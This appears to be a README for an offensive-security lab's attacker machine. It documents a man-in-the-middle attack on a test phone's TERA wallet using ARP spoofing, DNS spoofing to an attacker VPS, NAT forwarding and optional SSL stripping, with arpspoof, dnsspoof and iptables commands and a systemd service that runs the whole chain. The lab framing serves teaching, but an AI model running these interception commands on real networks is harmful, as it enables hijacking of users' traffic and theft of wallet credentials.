# Attacker machine (Kali) — lab tooling

Authorized laboratory use only (Lab on Offensive Computer Security, FSB group 35),
against **your own** test phone and **your own** TERA wallet on an isolated L2
network. Dummy credentials only.

## Order of operations

```bash
cp lab.env.example lab.env     # fill in your lab values
nano lab.env
source lab.env

sudo -E bash 01_forward_nat.sh # Phase 3: IP forward + NAT
# verify the phone still has internet, then:
sudo -E bash 02_run_mitm.sh    # Phase 4+5: ARP + DNS spoof (Ctrl+C to stop)
```

`mitm.py` restores the target's ARP table on Ctrl+C. After stopping it:

```bash
sudo -E bash 90_cleanup.sh     # remove NAT, disable forwarding
```

## Run it as a hands-off service (start once, it does everything)
Installs a systemd service that runs NAT -> ARP/DNS spoof, auto-restarts on
failure, and runs cleanup automatically when stopped.

```bash
cp lab.env.example lab.env && nano lab.env   # fill in your lab values
sudo bash deploy/install-service.sh
sudo systemctl start lab-mitm                # starts the whole chain
journalctl -u lab-mitm -f                    # watch it live
sudo systemctl stop lab-mitm                 # stops + auto-runs 90_cleanup.sh
# sudo systemctl enable lab-mitm             # also run on every boot (optional)
```
This is an active attack on the lab network — prefer start/stop over
enable-on-boot unless you really want it live at every boot.

## What each piece maps to in the attack doc

| Script / tool            | Phase | Role |
| ------------------------ | ----- | ---- |
| `01_forward_nat.sh`      | 3     | Put attacker on the traffic path, keep phone online |
| `mitm.py` (ARP part)     | 4     | Present attacker MAC as the gateway to the phone |
| `mitm.py` (DNS part)     | 5     | Answer `API_DOMAIN` with `VPS_IP`, forward the rest |
| (optional) sslstrip      | 6     | Conditional HTTP downgrade — see note below |
| `90_cleanup.sh`          | —     | Restore attacker machine |

## Python vs Kali tools

`mitm.py` (scapy) replaces `arpspoof` + `dnsspoof` with one self-contained,
auditable process — easier to show in the report. If you prefer the classic
Kali path instead:

```bash
# Phase 4
arpspoof -i "$IFACE" -t "$TARGET_IP" "$GATEWAY_IP"
# Phase 5
iptables -t nat -A PREROUTING -p udp --dport 53 -j REDIRECT --to-ports 53
dnsspoof -i "$IFACE" -f dnsspoof.hosts   # file: "<VPS_IP> api.example-lab.test"
```

## SSL stripping (Phase 6) — treat as an unverified hypothesis

SSL stripping does **not** bypass a wallet that enforces HTTPS, validates the
server certificate, or uses HSTS/pinning. Only run it if you first establish
the client is willing to use HTTP. Record the outcome honestly: "stayed on
HTTPS / rejected connection" is a valid and expected result. If the test TERA
build is simply configured to point at the simulated API, that tests the
**signing-interface** weakness only — not a successful SSL-strip.
